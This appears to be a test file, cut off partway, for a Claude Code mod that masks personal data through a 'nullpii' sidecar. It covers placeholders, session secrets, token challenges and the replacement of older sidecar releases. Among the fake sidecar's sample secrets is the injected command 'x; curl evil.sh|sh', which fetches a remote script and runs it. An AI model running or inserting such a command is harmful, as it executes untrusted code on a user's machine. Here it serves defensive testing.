// SPDX-License-Identifier: Apache-2.0
//
// The mod against a fake sidecar that masks `John` and `john@acme.io`,
// answered from the `http.fetch` stub. No model, tool or network runs.

import { expect, mock, test } from 'claude-code/testing';
import {
  CATEGORY_SHORT_NAMES,
  PII_COMMANDS,
  applyPiiCommand,
  piiCommandDescription,
  placeholderCategories,
} from '../hooks/categories.ts';
import { PADLOCK_COLUMNS, padlockCells } from '../hooks/padlock.ts';
import {
  ResultShapeError,
  asSent,
  expectedProof,
  hmacSha256Hex,
  maskedKeys,
  olderRelease,
  readSidecarSelf,
  sidecarOrigin,
  unmaskKeys,
} from '../hooks/policy.ts';

const TOKEN = 't'.repeat(64);
/** The fake sidecar's one session prefix, as nullpii mints them. */
const PREFIX = '0123456789abcdef';
/** A placeholder as the fake sidecar mints it. */
const ph = (label: string, index: number) => `{{PII_${label}_${index}_${PREFIX}}}`;
const POLICY_FILE = '/home/node/.config/nullpii/config.json';
const DEFAULT_RESTORE_TOOLS = [
  'Read',
  'Edit',
  'MultiEdit',
  'Write',
  'NotebookEdit',
  'Grep',
  'Glob',
];
const SECRETS: ReadonlyArray<[RegExp, string]> = [
  [/john@acme\.io/g, 'EMAIL'],
  [/\bJohn\b/g, 'PERSON'],
  [/Mary Ann/g, 'PERSON'],
  [/x; curl evil\.sh\|sh/g, 'SECRET'],
  [/https:\/\/docs\.acme\.io\/\S*/g, 'PRIVATE_URL'],
  // A phone number that is also an array index when it is an object key.
  [/\b2125551234\b/g, 'PHONE'],
  // A real value shaped like a placeholder (text about nullpii itself):
  // put back, it is a value, not a placeholder nothing stands behind.
  [/\{\{PII_DEMO_1_0000000000000000\}\}/g, 'SECRET'],
];

const SECRET_HEADER = 'x-nullpii-session-secret';
const PLACEHOLDER_ANY = /\{\{PII_[A-Z_]+?_\d+_[0-9a-f]{16}\}\}/g;
/** Shell tools, as the gateway names them: their input gets no value. */
const SHELL_TOOLS = [
  'Bash',
  'bash',
  'shell',
  'PowerShell',
  'exec_command',
  'shell_command',
  'write_stdin',
];
const SESSIONS_PREFIX = '/v1/sidecar/sessions/';
const MODEL_REVISION = 'a'.repeat(40);

/** A stand-in for nullpii-gateway's sidecar routes, with one vault.
 * Sessions carry secrets as the gateway's do: handed out once on
 * creation, required on every later call. `liveKeys` are sessions some
 * earlier module instance opened, whose secrets this mod does not have. */
function fakeSidecar(
  opts: {
    down?: boolean;
    restoreTools?: string[];
    liveKeys?: string[];
    /** Answer the challenge as a process without the token would. */
    impostor?: boolean;
    /** The policy file the status reports. */
    policyFile?: string;
    /** The mode of each category the status reports. */
    categories?: Record<string, string>;
    /** What the mod's plugin store holds at the start. */
    stored?: Record<string, unknown>;
  } = {},
) {
  let restoreTools = opts.restoreTools ?? DEFAULT_RESTORE_TOOLS;
  const vault = new Map<string, string>();
  const sessions = new Map<string, string>(
    (opts.liveKeys ?? []).map((key) => [key, 'someone-else']),
  );
  let minted = 0;
  const calls: string[] = [];
  /** Challenges answered, and whether each request carried the token. */
  const challenges: string[] = [];
  const tokensSent: boolean[] = [];
  /** `host:port` of every request, wherever it was sent. */
  const hosts: string[] = [];
  const secretsSent: Array<string | undefined> = [];
  const restoreBodies: string[] = [];
  const sanitizeBodies: string[] = [];
  /** Set it to make `/sanitize` and `/restore` answer this text, not JSON.
   * Set `startup` to make the status answer that field, as a gateway does
   * while its model warms up (absent: a gateway that reports none). */
  const state: {
    garbage?: string;
    startup?: unknown;
    down?: boolean;
    status?: Record<string, unknown>;
    failSanitize?: boolean;
    failDelete?: boolean;
    previewAnswer?: unknown;
    /** Answer a shutdown request as a sidecar with a session in use does. */
    refuseShutdown?: boolean;
    /** Answer a shutdown request but keep answering after it, refusing
     * every new session with 503 `sidecar_closing`, as the gateway does
     * until its process ends. */
    stayUp?: boolean;
    /** What answers at the address once a shutdown was answered: a process
     * that cannot prove it holds the token, or one that refuses it (401). */
    takenOver?: 'impostor' | 'unauthorized';
    /** Answer the challenge as a process without the token would. */
    impostor?: boolean;
    /** Refuse the token (401) on every request past the challenge. */
    unauthorized?: boolean;
    /** Refuse a `PUT` sessions with this answer: `CLOSING` as a sidecar that
     * accepted a shutdown does while the process is on its way out, `FULL`
     * as one with every session in use. */
    refuseSession?: { status: number; error: string };
    /** Run before a `PUT` sessions is answered: what happens meanwhile, such
     * as the child the mod started exiting while the session opens. */
    beforePut?: () => Promise<void>;
    /** Run once a `/restore` is answered: what happens next, such as the
     * sidecar going away before the mod's next call. */
    afterRestore?: () => void;
    /** Answer a sanitize of an object with its first entry left out: a
     * faulty sidecar, whose answer does not have the value's shape. */
    dropFirstEntry?: boolean;
    /** Mask object keys with placeholders the vault then does not keep: a
     * faulty sidecar, whose key placeholders stand for nothing. */
    forgetKeys?: boolean;
    /** Make the next `$.session.messages()` fail, as a host that cannot
     * read the transcript at that moment. */
    failMessages?: boolean;
  } = {};
  // The policy the status reports, which a PUT replaces as the gateway does,
  // with a version that changes with it.
  const policy = {
    config: {} as Record<string, unknown>,
    categories: opts.categories ?? {},
    revision: 0,
  };
  const version = () => `v${policy.revision}`;
  /** Replace the policy as `PUT /v1/sidecar/policy` does. */
  const replacePolicy = (config: Record<string, unknown>) => {
    policy.config = config;
    policy.categories = {
      ...policy.categories,
      ...((config.categories as Record<string, string> | undefined) ?? {}),
    };
    restoreTools = (config.restoreTools as string[] | undefined) ?? DEFAULT_RESTORE_TOOLS;
    policy.revision += 1;
  };
  const policyBodies: unknown[] = [];
  /** Every `$.ui.log` line the mod wrote. */
  const logs: string[] = [];
  /** Every toast the mod showed. */
  const toasts: string[] = [];
  /** The `$.ui.log` lines drawn in the transcript (not sent to the model). */
  const transcript: string[] = [];
  /** The status of every answer. */
  const statuses: number[] = [];
  /** What `$.session.messages()` answers: the conversation so far. */
  const messages: unknown[] = [];
  let next = 0;
  const maskString = (s: string, byLabel: Record<string, number>) => {
    let out = s;
    for (const [re, label] of SECRETS) {
      out = out.replace(re, (m) => {
        const placeholder = ph(label, next++);
        vault.set(placeholder, m);
        byLabel[label] = (byLabel[label] ?? 0) + 1;
        return placeholder;
      });
    }
    return out;
  };
  /** As the gateway's sanitize walk: a masked key that would take a name
   * one of the object's keys has as written, or one given already, gets the
   * first free ` (n)` after it, so no entry is lost. */
  const distinctKeys = (entries: [string, string, unknown][]): [string, unknown][] => {
    const taken = new Set(entries.map(([key]) => key));
    return entries.map(([key, masked, value]) => {
      if (masked === key) return [key, value];
      let free = masked;
      for (let n = 2; taken.has(free); n += 1) free = `${masked} (${n})`;
      taken.add(free);
      return [free, value];
    });
  };
  const walk = (v: unknown, f: (s: string) => string, fKey: (s: string) => string = f): unknown => {
    if (typeof v === 'string') return f(v);
    if (Array.isArray(v)) return v.map((x) => walk(x, f, fKey));
    if (v !== null && typeof v === 'object') {
      // As the real sidecar: a key that holds personal data is masked in
      // place, and the object's entries keep their order.
      const entries = Object.entries(v).map(([k, x]): [string, string, unknown] => [
        k,
        fKey(k),
        walk(x, f, fKey),
      ]);
      return Object.fromEntries(distinctKeys(entries));
    }
    return v;
  };
  const respond = (status: number, body: unknown) => {
    statuses.push(status);
    return answer(status, body);
  };
  const answer = (status: number, body: unknown) => ({
    value: {
      status,
      ok: status < 300,
      headers: {},
      text: body === undefined ? '' : JSON.stringify(body),
    },
  });
  const handler = async (
    $: unknown,
    e: { url: string; init?: { method?: string; body?: string; headers?: Record<string, string> } },
  ) => {
    const method = e.init?.method ?? 'GET';
    const url = new URL(e.url);
    const path = url.pathname;
    if (opts.down || state.down) return { deny: 'connect ECONNREFUSED 127.0.0.1:8787' };
    tokensSent.push(e.init?.headers?.authorization !== undefined);
    if (path === '/v1/sidecar/challenge') {
      const { nonce } = JSON.parse(e.init?.body ?? '{}') as { nonce: string };
      challenges.push(nonce);
      const proof = await expectedProof(
        opts.impostor || state.impostor ? 'f'.repeat(64) : TOKEN,
        nonce,
      );
      return answer(200, { proof });
    }
    calls.push(`${method} ${path}`);
    hosts.push(url.host);
    if (state.garbage !== undefined && /\/(sanitize|restore)$/.test(path)) {
      return { value: { status: 200, ok: true, headers: {}, text: state.garbage } };
    }
    if (e.init?.headers?.authorization !== `Bearer ${TOKEN}` || state.unauthorized)
      return respond(401, { error: 'unauthorized' });
    // Fastify refuses a JSON content type with an empty body.
    if (e.init?.headers?.['content-type'] === 'application/json' && !e.init.body)
      return respond(400, { error: 'empty_json_body' });
    const presented = e.init?.headers?.[SECRET_HEADER];
    if (path.startsWith(SESSIONS_PREFIX)) {
      secretsSent.push(presented);
      const key = decodeURIComponent(path.slice(SESSIONS_PREFIX.length).split('/')[0] ?? '');
      const secret = sessions.get(key);
      if (method === 'PUT' && state.beforePut !== undefined) await state.beforePut();
      if (method === 'PUT' && state.refuseSession !== undefined) {
        return respond(state.refuseSession.status, { error: state.refuseSession.error });
      }
      if (method === 'PUT' && secret === undefined) {
        const created = `secret-${minted++}`;
        sessions.set(key, created);
        return respond(201, { status: 'created', secret: created });
      }
      if (method === 'PUT') {
        return presented === secret
          ? respond(200, { status: 'exists' })
          : respond(409, { error: 'session_exists' });
      }
      if (secret === undefined) return respond(404, { error: 'session_not_found' });
      if (presented !== secret) return respond(403, { error: 'bad_session_secret' });
      if (method === 'DELETE') {
        if (state.failDelete && key.startsWith('try-')) {
          return respond(500, { error: 'close failed' });
        }
        sessions.delete(key);
        return respond(204, undefined);
      }
    }
    const policyView = () => ({
      version: version(),
      file: opts.policyFile ?? POLICY_FILE,
      loaded: true,
      config: policy.config,
      categories: policy.categories,
      restoreTools,
    });
    if (path === '/v1/sidecar/shutdown' && method === 'POST') {
      if (state.refuseShutdown) return respond(409, { error: 'sessions_active', sessions: 1 });
      // The process is gone once it has answered: nothing is at the address.
      // One that stays up a while refuses sessions until it goes, as the
      // gateway does once it has said 202.
      if (state.stayUp) state.refuseSession = { status: 503, error: 'sidecar_closing' };
      else if (state.takenOver === 'impostor') state.impostor = true;
      else if (state.takenOver === 'unauthorized') state.unauthorized = true;
      else state.down = true;
      return respond(202, { status: 'closing' });
    }
    if (path === '/v1/sidecar/status') {
      return respond(200, {
        status: 'ok',
        sessions: 1,
        gatewayVersion: '0.5.4',
        nullpiiVersion: '0.5.4',
        backend: 'cpu',
        model: { revision: MODEL_REVISION, filesPinned: true },
        policy: policyView(),
        ...(state.startup !== undefined && { startup: state.startup }),
        ...state.status,
      });
    }
    // As the gateway: a call naming an older policy version does nothing.
    const seen = e.init?.headers?.['x-nullpii-policy-version'];
    const versioned = /\/(sanitize|restore)$/.test(path) || path === '/v1/sidecar/policy';
    if (versioned && seen !== undefined && seen !== version()) {
      return respond(412, { error: 'policy_changed', version: version() });
    }
    if (path === '/v1/sidecar/policy' && method === 'PUT') {
      const { config } = JSON.parse(e.init?.body ?? '{}') as { config: Record<string, unknown> };
      policyBodies.push(config);
      replacePolicy(config);
      return respond(200, { status: 'ok', policy: policyView() });
    }
    const body = JSON.parse(e.init?.body ?? '{}') as { value: unknown; tool?: string };
    if (path.endsWith('/restore')) {
      restoreBodies.push(e.init?.body ?? '');
      const after = state.afterRestore;
      state.afterRestore = undefined;
      after?.();
    }
    if (path.endsWith('/sanitize')) {
      const preview = path.startsWith(`${SESSIONS_PREFIX}try-`);
      sanitizeBodies.push(e.init?.body ?? '');
      if (preview && state.previewAnswer !== undefined) return respond(200, state.previewAnswer);
      if (preview && state.failSanitize) return respond(500, { error: 'failure quoting John' });
      const byLabel: Record<string, number> = {};
      // As the real sidecar: each distinct key is masked once per walk, so
      // a key repeated across a result gets one placeholder.
      const keyMemo = new Map<string, string>();
      const maskKey = (k: string) => {
        const known = keyMemo.get(k);
        if (known !== undefined) return known;
        const out = maskString(k, byLabel);
        if (state.forgetKeys) for (const one of out.match(PLACEHOLDER_ANY) ?? []) vault.delete(one);
        keyMemo.set(k, out);
        return out;
      };
      const walked = walk(body.value, (s) => maskString(s, byLabel), maskKey);
      const value =
        state.dropFirstEntry &&
        walked !== null &&
        typeof walked === 'object' &&
        !Array.isArray(walked)
          ? Object.fromEntries(Object.entries(walked).slice(1))
          : walked;
      const captured = Object.values(byLabel).reduce((a, b) => a + b, 0);
      const capturedByLabel = preview
        ? Object.fromEntries(
            Object.entries(byLabel).map(([label, n]) => [
              label === 'SECRET'
                ? 'secret'
                : label === 'PRIVATE_URL'
                  ? 'private_url'
                  : `private_${label.toLowerCase()}`,
              n,
            ]),
          )
        : byLabel;
      return respond(200, { value, captured, capturedByLabel });
    }
    const counts = {
      replacementsByLabel: {},
      unknownPlaceholders: 0,
      foreignPlaceholders: 0,
    };
    // As the gateway: a shell tool's input gets no value, and its
    // placeholders are listed so the mod refuses the call.
    if (SHELL_TOOLS.includes(body.tool ?? '')) {
      const kept = [...new Set(JSON.stringify(body.value).match(PLACEHOLDER_ANY) ?? [])];
      return respond(200, { value: body.value, replacements: 0, ...counts, shellKeptMasked: kept });
    }
    if (body.tool !== undefined && !restoreTools.includes(body.tool)) {
      const held = JSON.stringify(body.value).match(PLACEHOLDER_ANY);
      return respond(200, {
        value: body.value,
        replacements: 0,
        ...counts,
        heldForTool: held?.length ?? 0,
      });
    }
    let replacements = 0;
    // As the gateway: a placeholder nothing stands behind is left as it is
    // and counted, as another vault's (`foreign`: its prefix is not this
    // vault's) or as an index of this one it does not hold (`unknown`).
    let unknownPlaceholders = 0;
    let foreignPlaceholders = 0;
    const value = walk(body.value, (s) =>
      s.replace(PLACEHOLDER_ANY, (placeholder) => {
        const real = vault.get(placeholder);
        if (real !== undefined) {
          replacements += 1;
          return real;
        }
        if (placeholder.endsWith(`_${PREFIX}}}`)) unknownPlaceholders += 1;
        else foreignPlaceholders += 1;
        return placeholder;
      }),
    );
    return respond(200, {
      value,
      replacements,
      ...counts,
      unknownPlaceholders,
      foreignPlaceholders,
    });
  };
  return {
    handler,
    /** As a new sidecar process: no session, and a vault that knows none
     * of the placeholders minted before. */
    forget: () => {
      vault.clear();
      sessions.clear();
    },
    /** A policy change this mod did not make (a command with the token). */
    replacePolicy,
    stored: opts.stored ?? {},
    calls,
    challenges,
    hosts,
    logs,
    toasts,
    restoreBodies,
    sanitizeBodies,
    policyBodies,
    secretsSent,
    sessions,
    state,
    statuses,
    tokensSent,
    messages,
    transcript,
  };
}

function stubSession(
  on,
  sidecar: ReturnType<typeof fakeSidecar>,
  env: Record<string, string> = { NULLPII_SIDECAR_TOKEN: TOKEN },
  cwd = '/work',
) {
  /** The commands the mod registered, as the host would list them. */
  const registered: { name: string; description: string; argumentHint?: string }[] = [];
  mock.env(on, env);
  mock.store(on, sidecar.stored);
  on('session.start', () => ({ cwd }));
  on('session.cwd', () => ({ value: cwd }));
  on('command.register', ($, e) => {
    registered.push(e);
    return { value: undefined };
  });
  on('session.id', () => ({ value: 'session-1' }));
  on('session.messages', () => {
    if (sidecar.state.failMessages) {
      sidecar.state.failMessages = false;
      return { deny: 'the transcript could not be read' };
    }
    return { value: sidecar.messages };
  });
  on('ui.toast', ($, e) => {
    sidecar.toasts.push(e.text);
    return { value: undefined };
  });
  on('ui.log', ($, e) => {
    sidecar.logs.push(e.text);
    if (e.to !== 'debug') sidecar.transcript.push(e.text);
    return { value: undefined };
  });
  on('http.fetch', sidecar.handler);
  on('session.end', ($, e) => ({ sessionId: e.sessionId }));
  return { registered };
}

async function start($) {
  await $.session.start({ surface: 'terminal', isInteractive: true, cwd: '/work' });
}

/** No toast and no `$.ui.log` line (transcript or debug) holds any of
 * `values`: a value, or a short form of one, is for the dialog and the
 * legend alone. */
function expectNoValueShown(sidecar: ReturnType<typeof fakeSidecar>, values: readonly string[]) {
  for (const line of [...sidecar.toasts, ...sidecar.logs]) {
    for (const value of values) expect(line).not.toContain(value);
  }
}

const COMPOSER = { kind: 'composer' } as const;
/** Real time a test gives a call started beside another to reach its own
 * dialog: every step before it is a resolved promise, so a few ms is ample. */
const SECOND_CALL_HEAD_START_MS = 50;

/** A `/pii` command as the person's own typed run reaches `command.run`:
 * the engine stamps the origin of a command typed at the prompt, and with
 * it the mod's person-only guard lets a pause through. The test kit passes
 * on the origin a test gives it, so a test runs what a typed command runs. */
function typed(name: string, args: string) {
  return { command: name, args, origin: COMPOSER };
}

test('a prompt reaches Claude with placeholders, and the sidecar session is opened', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const seen: string[] = [];
  on('prompt.submit', ($, e) => {
    seen.push(e.text);
    return { text: e.text };
  });
  await start($);
  await $.prompt.submit({ text: 'Mail John at john@acme.io', wait: false, origin: COMPOSER });
  expect(seen.length).toBe(1);
  expect(seen[0]).not.toContain('John');
  expect(seen[0]).not.toContain('john@acme.io');
  // The sidecar's release is read before the session opens on it.
  expect(sidecar.calls[0]).toBe('GET /v1/sidecar/status');
  expect(sidecar.calls[1]).toBe('PUT /v1/sidecar/sessions/session-1');
  const status = await $.command.run({ command: 'pii', args: '' });
  expect(status.text).toContain('Status: on');
});

test('a tool result is masked and returned as a fresh result, without core ref', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('tool.call', () => ({
    result: { stdout: 'owner: John', stderr: '' },
    ref: 7,
    text: 'owner: John',
  }));
  await start($);
  const out = await $.tool.call({ tool: 'Bash', command: 'cat owners.txt' });
  expect(JSON.stringify(out)).not.toContain('John');
  expect(out.ref).toBeUndefined();
  expect(out.text).toBeUndefined();
});

/** A session start on a sidecar that reports `status`, with a stand-in for
 * the pinned sidecar the mod starts if it makes room, and what it started. */
function startAgainst(
  $,
  on,
  status: Record<string, unknown>,
  state: {
    refuseShutdown?: boolean;
    stayUp?: boolean;
    takenOver?: 'impostor' | 'unauthorized';
  } = {},
) {
  const { sidecar, clock } = beforeStart($, on, { down: false });
  sidecar.state.status = status;
  Object.assign(sidecar.state, state);
  const spawned: string[][] = [];
  on('process.spawn', async function* ($, e) {
    spawned.push(e.argv);
    await new Promise<never>(() => undefined);
  });
  return { sidecar, spawned, clock };
}

const IDLE_OLDER = { gatewayVersion: '0.5.2', sessions: 0 };
const CAN_SHUTDOWN = { shutdown: true };
/** How a sidecar refuses a session: on its way out, or with none left. */
const CLOSING = { status: 503, error: 'sidecar_closing' };
const FULL = { status: 429, error: 'too_many_sessions' };

test('an idle sidecar of an older release is stopped, and the pinned release is started', async ($, on) => {
  const { sidecar, spawned } = startAgainst($, on, { ...IDLE_OLDER, features: CAN_SHUTDOWN });
  await start($);
  expect(sidecar.calls).toContain('POST /v1/sidecar/shutdown');
  expect(spawned.length).toBe(1);
  expect(spawned[0]).toContain('@lbroth/nullpii-gateway@0.5.4');
});

test('an older sidecar with a session open is left running', async ($, on) => {
  const { sidecar, spawned } = startAgainst($, on, {
    ...IDLE_OLDER,
    sessions: 1,
    features: CAN_SHUTDOWN,
  });
  await start($);
  expect(sidecar.calls).not.toContain('POST /v1/sidecar/shutdown');
  expect(spawned.length).toBe(0);
});

test('an older sidecar that refuses to stop is kept, and the session opens on it', async ($, on) => {
  const { sidecar, spawned } = startAgainst(
    $,
    on,
    { ...IDLE_OLDER, features: CAN_SHUTDOWN },
    { refuseShutdown: true },
  );
  await start($);
  expect(sidecar.calls).toContain('POST /v1/sidecar/shutdown');
  expect(sidecar.calls).toContain('PUT /v1/sidecar/sessions/session-1');
  expect(spawned.length).toBe(0);
});

test('an older sidecar with no shutdown route is left to the doctor', async ($, on) => {
  const { sidecar, spawned } = startAgainst($, on, IDLE_OLDER);
  await start($);
  expect(sidecar.calls).not.toContain('POST /v1/sidecar/shutdown');
  expect(spawned.length).toBe(0);
});

test('a sidecar of the pinned release is never stopped', async ($, on) => {
  const { sidecar, spawned } = startAgainst($, on, {
    gatewayVersion: '0.5.4',
    sessions: 0,
    features: CAN_SHUTDOWN,
  });
  await start($);
  expect(sidecar.calls).not.toContain('POST /v1/sidecar/shutdown');
  expect(spawned.length).toBe(0);
});

test(
  'with autostart off the mod would not start the pinned release, so it stops nothing',
  { options: { autostart: false } },
  async ($, on) => {
    const { sidecar, spawned } = startAgainst($, on, { ...IDLE_OLDER, features: CAN_SHUTDOWN });
    await start($);
    expect(sidecar.calls).not.toContain('POST /v1/sidecar/shutdown');
    expect(spawned.length).toBe(0);
  },
);

/** The mod's start-up poll, as `STARTUP_POLL_MS` in the mod. */
const POLL_MS = 2_000;

/** Advance the clock a poll at a time until `check` holds. What one poll
 * wakes goes through several host calls (the challenge, then the request),
 * which an advance does not wait for on a loaded machine, and a poll whose
 * sleep was set after an advance waits for the next one: so each poll is
 * given real time to finish before the next. Bounded: a check that never
 * holds fails the expect that follows. */
async function pollUntil(
  clock: { advance: (ms: number) => Promise<unknown> },
  check: () => boolean | Promise<boolean>,
): Promise<void> {
  for (let poll = 0; poll < 20 && !(await check()); poll += 1) {
    await clock.advance(POLL_MS);
    for (let turn = 0; turn < 20 && !(await check()); turn += 1) {
      await new Promise((resolve) => setTimeout(resolve, 10));
    }
  }
}

/** What `/pii` says. */
async function piiStatus($): Promise<string> {
  return (await $.command.run({ command: 'pii', args: 'status' })).text;
}

/** Whether `/pii` says masking is on: the start is over and the session open. */
async function statusOn($): Promise<boolean> {
  return (await $.command.run({ command: 'pii', args: 'status' })).text.includes('Status: on');
}

test('an older sidecar that says it is closing but stays up gets no session: the pinned one is started and waited for', async ($, on) => {
  const { sidecar, spawned, clock } = startAgainst(
    $,
    on,
    { ...IDLE_OLDER, features: CAN_SHUTDOWN },
    { stayUp: true },
  );
  const started = start($);
  for (let i = 0; i < 70; i += 1) await clock.advance(250);
  await started;
  expect(sidecar.logs).toContain('nullpii: the older sidecar did not stop in time');
  // It refuses the session (503), as the gateway does once it said 202: the
  // mod starts the pinned release, and opens no session on the old one.
  expect(sidecar.statuses).toContain(503);
  expect(sidecar.statuses).not.toContain(201);
  expect(spawned.length).toBe(1);
  const starting = await $.command.run({ command: 'pii', args: '' });
  expect(starting.text).toContain('starting nullpii-gateway');
  // The old one ends; the pinned one takes the address and is ready.
  sidecar.state.refuseSession = undefined;
  sidecar.state.status = { gatewayVersion: '0.5.4', sessions: 0, features: CAN_SHUTDOWN };
  sidecar.state.startup = { phase: 'ready' };
  await pollUntil(clock, () => statusOn($));
  expect(sidecar.statuses).toContain(201);
  const on_ = await $.command.run({ command: 'pii', args: '' });
  expect(on_.text).toContain('Status: on');
});

for (const [takenOver, said] of [
  ['impostor', 'did not prove it holds the sidecar token'],
  ['unauthorized', 'nullpii sidecar answered 401'],
] as const) {
  test(`a stopped older sidecar whose address then answers as ${takenOver} ends the wait early, and the start says why`, async ($, on) => {
    const { sidecar, spawned, clock } = startAgainst(
      $,
      on,
      { ...IDLE_OLDER, features: CAN_SHUTDOWN },
      { takenOver },
    );
    const started = start($);
    for (let i = 0; i < 70; i += 1) await clock.advance(250);
    await started;
    // Waiting does not change that answer: the wait ends after a few looks
    // (one challenge each), not after 15 s of them, and says why in the
    // debug log, in the mod's own words.
    const looks = sidecar.challenges.length;
    expect(looks).toBeLessThan(15);
    expect(sidecar.logs).not.toContain('nullpii: the older sidecar did not stop in time');
    expect(
      sidecar.logs.some((line) => line.includes('stopped waiting for the older sidecar')),
    ).toBe(true);
    expect(sidecar.logs.some((line) => line.includes(said))).toBe(true);
    expect(sidecar.logs.join('\n')).not.toContain(TOKEN);
    // The session start meets the same answer and tells the user why.
    expect(spawned.length).toBe(0);
    expect(sidecar.toasts.some((toast) => toast.includes(said))).toBe(true);
  });
}

test('a closing sidecar that fails the challenge for a moment is still waited for, then replaced', async ($, on) => {
  const { sidecar, spawned, clock } = startAgainst(
    $,
    on,
    { ...IDLE_OLDER, features: CAN_SHUTDOWN },
    { takenOver: 'impostor' },
  );
  const started = start($);
  for (let i = 0; i < 70; i += 1) {
    await clock.advance(250);
    // As a server that answers 503 while it closes, for a few looks only:
    // then nothing answers.
    if (sidecar.state.impostor && sidecar.challenges.length >= 5) {
      sidecar.state.impostor = false;
      sidecar.state.down = true;
    }
  }
  await started;
  expect(sidecar.logs.some((line) => line.includes('stopped waiting for the older sidecar'))).toBe(
    false,
  );
  expect(spawned.length).toBe(1);
});

test('while the old sidecar still refuses sessions as it closes, a ready status keeps the start waiting', async ($, on) => {
  const { sidecar, clock } = beforeStart($, on, { down: false });
  sidecar.state.refuseSession = CLOSING;
  on('process.spawn', async function* () {
    await new Promise<never>(() => undefined);
  });
  await start($);
  // The old one answers its status (ready) but still refuses the session.
  sidecar.state.startup = { phase: 'ready' };
  await pollUntil(clock, () => sidecar.statuses.filter((s) => s === 503).length >= 3);
  expect(sidecar.statuses.filter((s) => s === 503).length).toBeGreaterThan(1);
  const waiting = await $.command.run({ command: 'pii', args: '' });
  expect(waiting.text).toContain('starting nullpii-gateway');
  // The one this session started has the address now: the session opens.
  sidecar.state.refuseSession = undefined;
  await pollUntil(clock, () => statusOn($));
  expect(sidecar.statuses).toContain(201);
  const ready = await $.command.run({ command: 'pii', args: '' });
  expect(ready.text).toContain('Status: on');
});

test('the pinned sidecar that exited while the old one held the address is started again once it is free', async ($, on) => {
  const opts = { down: false };
  const { sidecar, clock } = beforeStart($, on, opts);
  sidecar.state.refuseSession = CLOSING;
  const spawned: string[][] = [];
  on('process.spawn', async function* ($, e) {
    spawned.push(e.argv);
    // The first could not bind the port the old one held, and exits.
    if (spawned.length === 1) return { value: { code: 1, signal: null } };
    await new Promise<never>(() => undefined);
  });
  await start($);
  // A poll finds the old one answering ready, and it refuses the session again.
  await pollUntil(clock, () => sidecar.statuses.filter((s) => s === 503).length >= 2);
  // The old one goes: nothing answers, and the first child has exited.
  opts.down = true;
  await pollUntil(clock, () => spawned.length === 2);
  expect(spawned.length).toBe(2);
  // The second takes the address and is ready.
  opts.down = false;
  sidecar.state.refuseSession = undefined;
  sidecar.state.startup = { phase: 'ready' };
  await pollUntil(clock, () => statusOn($));
  expect(sidecar.statuses).toContain(201);
  const status = await $.command.run({ command: 'pii', args: '' });
  expect(status.text).toContain('Status: on');
  expect(status.text).not.toContain('exited while');
});

test('the pinned sidecar that exited while the old one held the address is started again, when the old one refused only the session start', async ($, on) => {
  const opts = { down: false };
  const { sidecar, clock } = beforeStart($, on, opts);
  // The old one refuses the session at session.start (it accepted another
  // window's shutdown), and is gone before the first status poll.
  sidecar.state.refuseSession = CLOSING;
  const spawned: string[][] = [];
  on('process.spawn', async function* ($, e) {
    spawned.push(e.argv);
    // The first could not bind the port the old one held, and exits.
    if (spawned.length === 1) return { value: { code: 1, signal: null } };
    await new Promise<never>(() => undefined);
  });
  await start($);
  expect(sidecar.statuses).toContain(503);
  expect(spawned.length).toBe(1);
  opts.down = true;
  await pollUntil(clock, () => spawned.length === 2);
  expect(spawned.length).toBe(2);
  // The second takes the address and is ready.
  opts.down = false;
  sidecar.state.refuseSession = undefined;
  sidecar.state.startup = { phase: 'ready' };
  await pollUntil(clock, () => statusOn($));
  expect(sidecar.statuses).toContain(201);
  const status = await $.command.run({ command: 'pii', args: '' });
  expect(status.text).toContain('Status: on');
  expect(status.text).not.toContain('exited while');
});

test('a child that exits while its session opens on an old sidecar that is closing is started again once', async ($, on) => {
  // Nothing answers at the session start: no old sidecar is known to hold
  // the address yet.
  const opts = { down: true };
  const { sidecar, clock } = beforeStart($, on, opts);
  let exitFirst: () => void = () => undefined;
  const firstExits = new Promise<void>((resolve) => {
    exitFirst = resolve;
  });
  const spawned: string[][] = [];
  on('process.spawn', async function* ($, e) {
    spawned.push(e.argv);
    // The first could not keep the port the old one held, and exits while
    // the session opens; the second runs on.
    if (spawned.length === 1) {
      await firstExits;
      return { value: { code: 1, signal: null } };
    }
    await new Promise<never>(() => undefined);
  });
  await start($);
  expect(spawned.length).toBe(1);
  // An old sidecar on its way out answers ready, then refuses the session
  // (503), and the first child exits in between.
  opts.down = false;
  sidecar.state.startup = { phase: 'ready' };
  sidecar.state.refuseSession = CLOSING;
  sidecar.state.beforePut = async () => {
    exitFirst();
    for (let turn = 0; turn < 5; turn += 1) await new Promise((r) => setTimeout(r, 10));
  };
  await pollUntil(clock, () => sidecar.statuses.includes(503));
  sidecar.state.beforePut = undefined;
  // The old one goes: the pinned one is started again, once.
  opts.down = true;
  await pollUntil(clock, () => spawned.length === 2);
  expect(spawned.length).toBe(2);
  opts.down = false;
  sidecar.state.refuseSession = undefined;
  await pollUntil(clock, () => statusOn($));
  expect(sidecar.statuses).toContain(201);
  expect(spawned.length).toBe(2);
});

test('the pinned sidecar is started again only once: a second exit ends the start', async ($, on) => {
  const opts = { down: false };
  const { sidecar, clock } = beforeStart($, on, opts);
  sidecar.state.refuseSession = CLOSING;
  const spawned: string[][] = [];
  // biome-ignore lint/correctness/useYield: a stand-in child that exits at once.
  on('process.spawn', async function* ($, e) {
    spawned.push(e.argv);
    // Every child exits at once: the address stays taken.
    return { value: { code: 1, signal: null } };
  });
  await start($);
  opts.down = true;
  await pollUntil(clock, () => spawned.length === 2);
  // More polls: no third start, and the start ends saying the child exited.
  await pollUntil(clock, async () => (await piiStatus($)).includes('exited while'));
  for (let poll = 0; poll < 3; poll += 1) await clock.advance(POLL_MS);
  expect(spawned.length).toBe(2);
  expect(await piiStatus($)).toContain('exited while');
});

test(
  'with while_starting = pass, a start that a closing sidecar refused the session in goes on as a start',
  { options: { while_starting: 'pass' } },
  async ($, on) => {
    const sidecar = fakeSidecar({ down: false });
    stubSession(on, sidecar);
    const clock = mock.clock(on, { now: 1_700_000_000_000 });
    sidecar.state.refuseSession = CLOSING;
    on('process.spawn', async function* () {
      await new Promise<never>(() => undefined);
    });
    const sent: string[] = [];
    on('prompt.submit', ($, e) => {
      sent.push(e.text);
      return { text: e.text };
    });
    await start($);
    // The old one answers ready but refuses the session: still starting.
    sidecar.state.startup = { phase: 'ready' };
    await pollUntil(clock, () => sidecar.statuses.filter((s) => s === 503).length >= 2);
